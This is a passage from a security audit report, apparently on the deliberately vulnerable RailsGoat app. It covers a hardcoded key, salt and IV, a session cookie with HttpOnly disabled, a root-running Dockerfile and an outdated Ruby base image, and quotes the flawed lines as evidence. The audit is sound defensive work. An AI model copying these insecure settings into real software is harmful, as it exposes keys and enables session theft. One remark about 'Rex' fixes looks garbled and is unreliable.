- **Explanation**: The salt used for access-token derivation and the initialization vector used for encryption are hardcoded in a source-controlled initializer. Anyone with repository access (or access to a leaked/packaged build, since this file ships in the deployed application) can recover these values. With `ACCESS_TOKEN_SALT`, an attacker can forge or brute-force access tokens whose security depends on the salt being secret. With a static, committed `RG_IV`, the encryption scheme using it becomes deterministic — identical plaintexts encrypt to identical ciphertexts, enabling pattern analysis and, depending on the mode (e.g., CBC), chosen-plaintext or bit-flipping attacks. These values should be generated randomly per environment (e.g., `SecureRandom`), stored in a secrets manager or Rails credentials, rotated, and never reused; IVs in particular must be unique/random per encryption operation rather than a global constant.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded as a constant in the source repository for all non-production environments. Anyone with read access to the repository (or a leaked copy of the code) obtains this key. Since the constant is defined globally and any code path that consumes `KEY` (e.g., encryption/decryption of data, token generation) will use the same value across all non-production deployments, an attacker who recovers ciphertext or tokens from a development, staging, or test instance can decrypt or forge them offline. Even though the production branch is empty, the hardcoded value remains a real secret-management weakness: keys must be generated per-environment and delivered via a secret store (ENV, encrypted credentials), never committed to source control. Note that in production the constant is never defined, which would raise `NameError` at runtime wherever `KEY` is referenced — an availability defect, but not an exploitable vulnerability.

## config/initializers/session_store.rb

### [HIGH] Session cookie without HttpOnly flag allows theft via XSS
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, which instructs the browser to make the `_railsgoat_session` cookie accessible to client-side JavaScript via `document.cookie`. An attacker who achieves even a stored or reflected XSS in the application (a common companion flaw) can read this cookie and exfiltrate it (e.g., to an attacker-controlled host), then replay it to hijack the victim's authenticated session without needing the victim's credentials. The cookie also lacks a `secure: true` flag, so it may additionally be transmitted over plain HTTP if the app serves non-TLS traffic. The fix is to enable `httponly: true` (the Rails default) and add `secure: true` so the cookie is only sent over HTTPS.

## openshift-configs/Dockerfile

### [MEDIUM] Container runs as root due to missing USER directive
- **File**: `openshift-configs/Dockerfile:1-10`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
...
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile never declares a `USER` directive, so the application runs as `root` (UID 0). If an attacker achieves remote code execution through the application (e.g., via a web request RCE or a malicious gem), they gain root privileges inside the container, which weakens container isolation, allows tampering with the full filesystem, and can facilitate container escape or privilege escalation depending on the host configuration. Note that while the file grants group ownership to root (gid 0) in preparation for OpenShift's arbitrary-UID runs, OpenShift only drops privileges if the image is actually run with a non-root security context — the image itself defaults to root, and nothing here enforces a non-root runtime.

### [LOW] EOL, vulnerable base image ruby:2.6.5
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 is an end-of-life runtime that no longer receives security patches, and the pinned patch level (2.6.5) predates numerous later security fixes in the Ruby interpreter and bundled libraries (e.g., fixes for `Rex`, OpenSSL binding issues, and CVEs addressed in later 2.6.x/2.7/3.x releases). An attacker exploiting a known interpreter or standard-library vulnerability in this version may achieve denial of service or code execution. The image should be upgraded to a supported, patched Ruby version.
